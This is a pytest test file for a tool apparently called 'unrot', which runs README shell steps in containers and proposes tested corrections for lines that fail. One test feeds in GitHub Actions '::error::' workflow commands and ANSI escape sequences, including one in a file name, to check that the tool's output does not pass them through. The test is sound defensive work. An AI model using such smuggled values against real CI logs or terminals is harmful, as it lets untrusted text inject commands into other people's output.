    done = _correct('```sh\ndemo "a # b"  # c\n```\n', more)
    assert done is not None and done.added == ('demo "a # b" --b  # c',)
    done = _correct('```sh\ndemo "it\'s" #c\n```\n', more)
    assert done is not None and done.added == ('demo "it\'s" --b #c',)
    done = _correct('<pre lang="sh"><code>pip install demo</code></pre>\n', more)
    assert done is not None and done.added == ('<pre lang="sh"><code>pip install demo --b</code></pre>',)


def test_a_command_goes_on_after_the_folder() -> None:
    above = Proposal("", above=("export X=1",))
    done = _correct("> ```sh\n> cd a && \\\n>   cd b && \\\n>   demo a\n> ```\n", above)
    assert done is not None and done.markdown == "> ```sh\n> cd a\n> cd b\n> export X=1\n> demo a\n> ```\n"
    assert done.end == 5
    done = _correct('```sh\nexport M="a && b" && demo a\n```\n', above)
    assert done is not None and done.added == ("export X=1",)
    done = _correct('<pre lang="sh">$ pip install demo\n$ demo a</pre>\n', above)
    assert done is not None and done.markdown.startswith(
        '<pre lang="sh">$ export X=1\n$ pip install demo\n')


def test_a_command_in_prose() -> None:
    markdown = "# Demo\n\nInstall it with `pip install demo`, then go.\n"
    steps = prepare_all(parse(markdown), markdown)
    assert steps[0].in_prose
    done = _correct(markdown, Proposal("", above=("pip install torch",)))
    assert done is not None and done.added == (
        "Install it with `pip install torch && pip install demo`, then go.",)
    done = _correct("# Demo\n\nInstall it with pip install demo: `pip install demo`.\n", Proposal("", swaps=(
        ("demo", "demo2"),)))
    assert done is not None and done.added == ("Install it with pip install demo: `pip install demo2`.",)


def test_nothing_to_change() -> None:
    markdown = "```sh\ndemo a\n```\n"
    assert _correct(markdown, Proposal("", swaps=(("b", "c"),))) is None
    assert _correct(markdown, Proposal("", swaps=(("a", "a"),))) is None
    assert _correct(markdown, Proposal("", swaps=(("em", "c"),))) is None  # not in the middle of a word


# -- what came of it -------------------------------------------------------------------------------

TWO = "```sh\ndemo a\ndemo b\n```\n\n```sh\ndemo c\n```\n"


def _outcome(*results: BlockResult) -> Outcome | None:
    """After a `cd x` above line 2 of TWO."""
    failed, before = _failed(TWO, "error: bad\n")
    corrected = correct(TWO, failed, Proposal("", above=("cd x",)))
    assert corrected is not None
    steps = prepare_all(parse(corrected.markdown), corrected.markdown)
    after = build(Path("README.md"), steps, dict(enumerate(results)), markdown=corrected.markdown,
                  strict=True)
    return outcome(before, after, failed, corrected)


def test_it_works_if_the_command_passes() -> None:
    assert _outcome(OK, OK) == Outcome(True, None)
    later = _outcome(BlockResult(2, "error: worse\n", 3, 0.1))
    assert later is not None and later.works and later.then is not None and later.then.line == 4
    next_block = _outcome(OK, BlockResult(2, "error: worse\n", 1, 0.1))
    assert next_block is not None and next_block.works and next_block.then is not None


def test_it_does_not_if_that_fails_in_any_way() -> None:
    assert _outcome(BlockResult(2, "error: another\n", 2, 0.1)) is None
    assert _outcome(BlockResult(2, "error: the new line\n", 1, 0.1)) is None


def test_it_only_gets_past_the_error() -> None:
    past = _outcome(BlockResult(1, "Error: OPENAI_API_KEY is not set\n", 2, 0.1))
    assert past is not None and not past.works
    assert _outcome(BlockResult(1, "Error: OPENAI_API_KEY is not set\n", 1, 0.1)) is None  # the new line


def test_it_was_cut_off() -> None:
    past = _outcome(BlockResult(None, "working\n", None, 3.0, timed_out=True, at_line=2))
    assert past is not None and not past.works and past.then is not None and past.then.timed_out
    assert _outcome(BlockResult(None, "error: bad\n", None, 3.0, timed_out=True, at_line=2)) is None


def test_a_program_that_asks() -> None:
    says = "Which one? [1/2]: Error starting: EOF when reading a line\nTraceback\nx.Exit: 1\n"
    past = _outcome(BlockResult(1, says, 2, 0.1))
    assert past is not None and not past.works


def test_the_error_of_bash_has_another_name_for_the_script() -> None:
    markdown = "```sh\nfoo\n```\n"
    says = "/tmp/unrot/step-1.sh: line 1: foo: command not found\n"
    failed, before = _failed(markdown, says)
    assert still_says(failed, before.blocks[0])
    assert not still_says(failed, _failed(markdown, "bar: command not found\n")[1].blocks[0])


def test_a_step_that_ends_with_exit_or_printed_an_error_before() -> None:
    assert _outcome(BlockResult(0, "done\n", None, 0.1, shell_exited=True), OK) == Outcome(True, None)
    assert _outcome(BlockResult(0, "error: bad\n", None, 0.1, shell_exited=True), OK) is None


def test_a_later_step_that_went_well_before() -> None:
    markdown = "```sh\ncd x\n```\n\n```sh\ndemo c\n```\n"
    steps = prepare_all(parse(markdown), markdown)
    bad = BlockResult(1, "error: bad\n", 1, 0.1)
    before = build(Path("README.md"), steps, {0: bad, 1: OK}, markdown=markdown, strict=True)
    failed = failure(before, steps, (), None)
    assert failed is not None
    corrected = correct(markdown, failed, Proposal("", swaps=(("x", "y"),)))
    assert corrected is not None
    after = build(Path("README.md"), steps, {0: OK, 1: bad}, markdown=corrected.markdown, strict=True)
    assert outcome(before, after, failed, corrected) is None


def test_it_prints_something_else_than_the_readme_shows(fix) -> None:
    readme = "```console\n$ demo --nmae x\nhello x\n```\n"
    bad = BlockResult(2, BAD.output, 1, 0.1)
    _, out, _ = fix(readme, bad, BlockResult(0, "bye\n", None, 0.1), options=("--strict",))
    assert "But it prints something else than the README shows" in out
    # In a later step that isn't the line's.
    readme = "```sh\ndemo --nmae x\n```\n\n```console\n$ demo y\nhello x\n```\n"
    _, out, _ = fix(readme, bad, OK, BlockResult(0, "bye\n", None, 0.1), options=("--strict",))
    assert "But it prints" not in out and "After it, line 7 goes wrong" in out


def test_one_file_at_a_time(capsys) -> None:
    assert main(["fix", ".", "--file", "a.md", "--file", "b.md"]) == 2
    assert "one file at a time" in capsys.readouterr().err


def test_what_only_the_reader_has_is_no_help_if_it_was_that_before() -> None:
    markdown = "```sh\npython3 run.py\n```\n"
    steps = prepare_all(parse(markdown), markdown, lambda path: False)
    report = build(Path("README.md"), steps, {}, markdown=markdown)
    [(failed, found)] = misplaced(report, steps, markdown, {"src/run.py", "a.py"}, (), None)
    assert found == [Proposal("where the project has that file", swaps=(("run.py", "src/run.py"),),
                              guess=True)]
    corrected = correct(markdown, failed, found[0])
    assert corrected is not None and outcome(report, report, failed, corrected) is None
    clean = "```sh\npython3 clean_data.py\n```\n"
    plan = prepare_all(parse(clean), clean, lambda path: False)
    [(_, there)] = misplaced(build(Path("README.md"), plan, {}, markdown=clean), plan, clean,
                             {"src/clean_data.py"}, (), None)
    assert there[0].swaps == (("clean_data.py", "src/clean_data.py"),)
    # Nothing that deletes, and no file of the tests.
    assert [*misplaced(report, steps, markdown, {"db/reset_run.py", "tests/run.py"}, (), None)] == []
    # It is the reader's own.
    assert [*misplaced(report, steps, markdown, {"a.py"}, (), None)] == []


def _search(found: list[Proposal], works: Collection[str], seconds: float = 900) -> Search:
    markdown = "```sh\ndemo a\n```\n"
    failed, before = _failed(markdown, "error: bad\n")

    def again(failed: Failure, corrected: Corrected) -> tuple[RunReport, list[Proposal]] | None:
        if "never run" in corrected.markdown:
            return None
        ok = any(w in corrected.markdown for w in works)
        steps = prepare_all(parse(corrected.markdown), corrected.markdown)
        last = corrected.end - 1
        return build(Path("README.md"), steps, {0: OK if ok else BlockResult(2, "error: bad\n", last, 0.1)},
                     markdown=corrected.markdown, strict=True), []

    return search(before, failed, markdown, found, again, lambda: seconds, lambda what: None)


def test_the_error_without_the_name_of_unrots_script() -> None:
    failed, _ = _failed("```sh\ncd x\n```\n",
                        "/tmp/unrot/block_1_ab.sh: line 1: cd: x: No such file or directory\n")
    assert what_it_says(failed) == "bash: cd: x: No such file or directory"


def test_a_folder_that_always_works_is_not_the_answer_yet() -> None:
    markdown = "```sh\ncd a\ndemo\n```\n"
    failed, before = _failed(markdown, "bash: cd: a: No such file or directory\n")

    def again(failed: Failure, corrected: Corrected) -> tuple[RunReport, list[Proposal]] | None:
        steps = prepare_all(parse(corrected.markdown), corrected.markdown)
        right = "cd c" in corrected.markdown
        return build(Path("README.md"), steps, {0: OK if right else BlockResult(2, "error: x\n", 2, 0.1)},
                     markdown=corrected.markdown, strict=True), []

    found = [Proposal("", swaps=(("cd a", f"cd {x}"),)) for x in ("b", "c", "d")]
    result = search(before, failed, markdown, found, again, lambda: 900, lambda what: None)
    assert [t.corrected.added for t in result.tries] == [("cd b",), ("cd c",)]
    assert [t.corrected.added for t in result.helped] == [("cd c",)]


def test_a_try_that_breaks_off_says_nothing() -> None:
    failed, before = _failed("```sh\ndemo a\n```\n", "error: bad\n")

    def again(failed: Failure, corrected: Corrected) -> tuple[RunReport, list[Proposal]] | None:
        raise BrokeOff("no space left")

    assert search(before, failed, "```sh\ndemo a\n```\n", _to("b1"), again, lambda: 900,
                  lambda what: None) == Search([], broke="no space left", runs=1)


def test_tries_that_break_off_count() -> None:
    failed, before = _failed("```sh\ndemo a\n```\n", "error: bad\n")

    def again(failed: Failure, corrected: Corrected) -> tuple[RunReport, list[Proposal]] | None:
        raise BrokeOff("no space left")

    result = search(before, failed, "```sh\ndemo a\n```\n", _to(*"bcdefghi"), again, lambda: 900,
                    lambda what: None, most=3)
    assert (result.runs, result.left) == (3, 5)
    said = "\n".join(text(before, failed, result))
    assert "couldn't" in said and "A try broke off: no space left" in said and "found no line" not in said


def _to(*names: str, guess: bool = False) -> list[Proposal]:
    return [Proposal("why", swaps=(("a", n),), guess=guess) for n in names]


def test_it_stops_at_the_first_that_works_but_lists_every_guess() -> None:
    sure = _search([*_to("b1", "b2", "b3"), *_to("b4", guess=True)], ["b2", "b3", "b4"])
    assert [t.corrected.added[0] for t in sure.tries] == ["demo b1", "demo b2"]
    guesses = _search([*_to("b1"), *_to("b2", "b3", "b4", guess=True)], ["b2", "b4"])
    assert [t.corrected.added[0] for t in guesses.helped] == ["demo b2", "demo b4"]


def test_a_command_that_lacks_one_thing_after_the_other() -> None:
    markdown = "```sh\ndemo\n```\n"
    failed, before = _failed(markdown, "error: bad\n")
    lacks = [Proposal(f"needs {x}", above=(f"pip install {x}",)) for x in ("b", "c", "d")]

    def again(failed: Failure, corrected: Corrected) -> tuple[RunReport, list[Proposal]] | None:
        steps = prepare_all(parse(corrected.markdown), corrected.markdown)
        has = sum(x in corrected.added[0].split() for x in ("b", "c"))
        result = OK if has == 2 else BlockResult(2, "error: x\n", 2, 0.1)
        return build(Path("README.md"), steps, {0: result}, markdown=corrected.markdown), lacks[has:has + 1]

    result = search(before, failed, markdown, [lacks[0], lacks[2]], again, lambda: 900, lambda what: None)
    assert [t.corrected.added for t in result.tries] == [("pip install b",), ("pip install b c",)]
    assert [t.proposal.why for t in result.helped] == ["needs b, and needs c"]


def test_what_may_help_alone_is_tried_alone_first() -> None:
    markdown = "```sh\ndemo\n```\n"
    failed, before = _failed(markdown, "error: bad\n")
    a, b = (Proposal("why", above=(f"pip install {x}",)) for x in "ab")

    def again(failed: Failure, corrected: Corrected) -> tuple[RunReport, list[Proposal]] | None:
        steps = prepare_all(parse(corrected.markdown), corrected.markdown)
        result = BlockResult(2, "error: x\n", 2, 0.1)
        return build(Path("README.md"), steps, {0: result}, markdown=corrected.markdown), [a, b]

    result = search(before, failed, markdown, [a, b], again, lambda: 900, lambda what: None)
    assert [t.corrected.added for t in result.tries] == [
        ("pip install a",), ("pip install b",), ("pip install a b",)]


def test_a_folder_that_is_wrong_is_not_the_only_one_tried() -> None:
    # `cd b` always works; what fails after it says that it's the wrong one.
    markdown = "```sh\ncd a\ndemo\n```\n"
    failed, before = _failed(markdown, "bash: cd: a: No such file or directory\n")

    def again(failed: Failure, corrected: Corrected) -> tuple[RunReport, list[Proposal]] | None:
        steps = prepare_all(parse(corrected.markdown), corrected.markdown)
        bad = BlockResult(2, "error: x\n", 2, 0.1)
        return build(Path("README.md"), steps, {0: OK if corrected.added == ("demo c",) else bad},
                     markdown=corrected.markdown), []

    found = [Proposal("why", swaps=(("cd a", "cd b"),)), Proposal("why", swaps=(("cd a", "demo c"),))]
    result = search(before, failed, markdown, found, again, lambda: 900, lambda what: None)
    assert [t.corrected.added for t in result.tries] == [("cd b",), ("demo c",)]


def test_a_try_that_unrots_own_time_ends() -> None:
    markdown = "```sh\ndemo a\n```\n"
    failed, before = _failed(markdown, "error: bad\n")
    left = iter((900, 0, 0, 0))

    def again(failed: Failure, corrected: Corrected) -> tuple[RunReport, list[Proposal]] | None:
        steps = prepare_all(parse(corrected.markdown), corrected.markdown)
        return build(Path("README.md"), steps, {}, out_of_time=0, total_timeout=1800,
                     markdown=corrected.markdown), []

    result = search(before, failed, markdown, _to("b1"), again, lambda: next(left), lambda what: None)
    assert (result.tries, result.runs) == ([], 1) and "were over" in result.broke


def test_the_same_error_with_another_address() -> None:
    a, b, c = (_failed("```sh\ndemo\n```\n", f"TypeError: <App at {x}> is bad in /tmp/{x}/a.py\n")[0]
               for x in ("0x7f00", "0x8abc", "0x1 not"))
    assert not other_error(a, b) and other_error(a, c)


def test_both_corrections_in_one() -> None:
    def add(*lines: str) -> Proposal:
        return Proposal("x", above=lines)

    assert both(add("sudo apt-get install -y a"), add("sudo apt-get install -y b a")) == add(
        "sudo apt-get install -y a b")
    tool = add("uv tool install --with 'a<2' 'demo[x]'")
    assert both(tool, add("uv tool install --with b 'demo[x]'")) == add(
        "uv tool install --with 'a<2' --with b 'demo[x]'")
    assert both(add("cd a"), add("pip install b")) == add("cd a", "pip install b")
    assert both(add("pip install b"), add("pip install b")) is None
    assert both(add("pip install a"), add("pip install -r b.txt")) == add(
        "pip install a", "pip install -r b.txt")


def test_it_has_so_many_tries_and_so_much_time() -> None:
    many = _search(_to(*(f"b{n}" for n in range(8))), [])
    assert (len(many.tries), many.left) == (MOST_TRIES, 8 - MOST_TRIES)
    assert _search(_to("b1", "b2"), ["b"], seconds=10) == Search([], 2)
    assert _search(_to("b1", "b1", "never run"), []).tries[1:] == []


def _text(result: Search, readme: str = "README.md") -> str:
    failed, before = _failed("```sh\ndemo a\n```\n", "error: bad\n")
    before.readme = readme
    return "\n".join(text(before, failed, result))


def test_what_it_prints() -> None:
    assert _text(_search(_to("b1"), ["b1"])) == """\
In README.md, line 2 fails: error: bad
The command: demo a

Suggestion, tested in a fresh container:
- demo a
+ demo b1
Why: why.
Line 2 now works.

Read it before you use it: running isn't proof that it's what you meant."""
    said = _text(_search(_to("b1", "b2", guess=True), ["b"]))
    assert "Did you mean one of these? Each ran in a fresh container:" in said
    assert "Read them before you use one: running isn't proof" in said
    assert "Did you mean this? It ran in a fresh container:" in _text(_search(_to("b1", guess=True), ["b"]))
    assert "No correction that unrot tried works:\n  - demo a\n  + demo b1" in _text(_search(_to("b1"), []))
    found = [Proposal("why", above=("sudo apt-get install -y x",))]
    assert "Note: `apt-get` is only for Ubuntu and Debian." in _text(_search(found, ["-y x"]))
    skip = 'If line 2 is right as it is, say so in a line above its block: <!-- unrot: skip "why" -->'
    said = _text(Search())
    assert "unrot found no line to suggest for it." in said and skip in said
    assert skip in _text(_search(_to("b1", guess=True), ["b"]))


def test_no_text_of_the_readme_is_a_command_to_github_or_the_terminal() -> None:
    markdown = "```sh\n::error::x \x1b[31m\n```\n"
    failed, before = _failed(markdown, "::error::y\n")
    corrected = Corrected(markdown, 2, 2, ("::error::x \x1b[31m",), ("::error::z",), 2, 0, 0)
    result = Search([Try(Proposal("::error::why"), corrected, Outcome(True, None))])
    before.readme = "::error::x.md"
    said = "\n".join(text(before, failed, result))
    assert not any(line.lstrip().startswith("::") for line in said.split("\n")) and "\x1b" not in said
    assert "\x1b" not in json.dumps(as_json(before, failed, result)).replace("\\u001b", "\x1b")


# -- the command -----------------------------------------------------------------------------------


class Shell(FakeShell):
    def look(self, command: str, timeout: float = 30) -> str:
        return "--name\n" if "demo --help" in command else ""


@pytest.fixture
def fix(tmp_path, monkeypatch, capsys):
    """`unrot fix` on a README whose steps come to these results: exit code, stdout, the scripts that ran."""
    def run(readme: str, *results: BlockResult, options: tuple[str, ...] = ()):
        monkeypatch.setattr(cli, "ensure_image", lambda image: "x")
        monkeypatch.setattr(cli, "ShellSession", Shell)
        FakeShell.results, FakeShell.calls = list(results), []
        repo = tmp_path / "demo"
        if not repo.exists():
            repo = _make_repo(tmp_path)
        _write(repo, readme)
        code = main(["fix", *options, str(repo)])
        assert (repo / "README.md").read_text() == readme  # as it was
        return code, capsys.readouterr().out, [c[1] for c in FakeShell.calls if c[0] == "run"]
    return run


BAD = BlockResult(2, "demo: error: unrecognized arguments: --nmae x\n", 1, 0.1)
README = "# Demo\n\n```sh\ndemo --nmae x\n```\n"


def test_fix_runs_a_corrected_copy_from_the_start(fix) -> None:
    code, out, ran = fix("```sh\npip install demo\n```\n\n" + README, OK, BAD, OK, OK)
    assert code == EXIT_FAIL
    assert ran == ["pip install demo\n", "demo --nmae x\n", "pip install demo\n", "demo --name x\n"]
    assert "- demo --nmae x\n+ demo --name x\n" in out and "Line 8 then runs without an error." in out
    assert "Did you mean this?" in out


def test_fix_with_json(fix) -> None:
    code, out, _ = fix(README, BAD, BAD, options=("--json",))
    said = json.loads(out)
    assert code == said["exit_code"] == EXIT_FAIL and said["verdict"] == "fail"
    assert said["fix"]["line"] == 4 and said["fix"]["not_tried"] == 0
    assert said["fix"]["tries"] == [{
        "line": 4, "remove": ["demo --nmae x"], "add": ["demo --name x"],
        "why": "an option that the program has", "guess": True, "by_ai": False, "notes": [],
        "result": "still fails", "then": None}]


def test_fix_has_nothing_to_do(fix) -> None:
    code, out, ran = fix(README, OK)
    assert (code, len(ran)) == (EXIT_PASS, 1)
    assert out == "Nothing in README.md fails, so there is nothing to correct.\n"


def test_fix_says_what_nobody_checked(fix) -> None:
    code, out, _ = fix(README, BlockResult(1, "Error: OPENAI_API_KEY is not set\n", 1, 0.1))
    assert code == EXIT_PASS and "Nothing in" not in out
    assert "Not every step works, or could be checked:\n  line 4: needs an API key" in out


def test_fix_tries_the_file_that_the_project_has(fix, tmp_path) -> None:
    repo = _make_repo(tmp_path)
    (repo / "src").mkdir()
    (repo / "src/index.js").write_text("1\n")
    code, out, ran = fix("```sh\nnode index.js\n```\n", OK)
    assert (code, ran) == (EXIT_PASS, ["node src/index.js\n"])
    assert "Did you mean this?" in out and "+ node src/index.js\n" in out
    assert "line 2 may be wrong: the project has no index.js there\n" in out


def test_fix_says_how_unrot_helped(fix, tmp_path) -> None:
    before = build(Path("README.md"), [], {})
    after = build(Path("README.md"), [], {})
    after.notes += ["line 3 only works as root: unrot put `sudo` in front", "line 9 only works as root: x"]
    assert with_help(before, after, Corrected("", 3, 3, ("a",), ("b",), 3, 0, 0)) == (after.notes[0],)


def test_fix_moves_the_lines_to_skip(fix) -> None:
    readme = "```sh\ndemo a\n```\n\n```sh\ndemo b\n```\n"
    no_env = BlockResult(1, "Error: export DEMO_HOME=/tmp/x\n", 1, 0.1)
    _, out, ran = fix(readme, no_env, OK, options=("--strict", "--skip-line", "6"))
    assert ran == ["demo a\n", "export DEMO_HOME=/tmp/x\ndemo a\n"]
    assert "+ export DEMO_HOME=/tmp/x\n" in out


def test_a_failure_has_a_command() -> None:
    markdown = "```sh\ndemo a\n```\n"
    steps: list[Step] = prepare_all(parse(markdown), markdown)
    passed = build(Path("README.md"), steps, {0: OK}, markdown=markdown)
    assert failure(passed, steps, (), None) is None


@pytest.mark.docker
def test_fix_in_a_container(tmp_path, base_image, capsys) -> None:
    repo = _make_repo(tmp_path)
    (repo / "app/server").mkdir(parents=True)
    (repo / "app/server/main.sh").write_text("echo served\n")
    _write(repo, "# Demo\n\n```console\n$ cd server\n$ bash main.sh\nserved\n```\n")
    assert main(["fix", "--strict", str(repo)]) == EXIT_FAIL
    out = capsys.readouterr().out
    assert "- $ cd server\n+ $ cd app/server\n" in out and "Line 4 now works." in out


@pytest.mark.docker
@pytest.mark.network
def test_fix_finds_the_package_of_a_program(tmp_path, base_image, capsys) -> None:
    repo = _make_repo(tmp_path)
    (repo / "show.py").write_text("import subprocess\nsubprocess.run(['tree', '--version'], check=True)\n")
    _write(repo, "# Demo\n\n```sh\npython3 show.py\n```\n")
    assert main(["fix", "--strict", str(repo)]) == EXIT_FAIL
    assert "+ sudo apt-get install -y tree\n" in capsys.readouterr().out
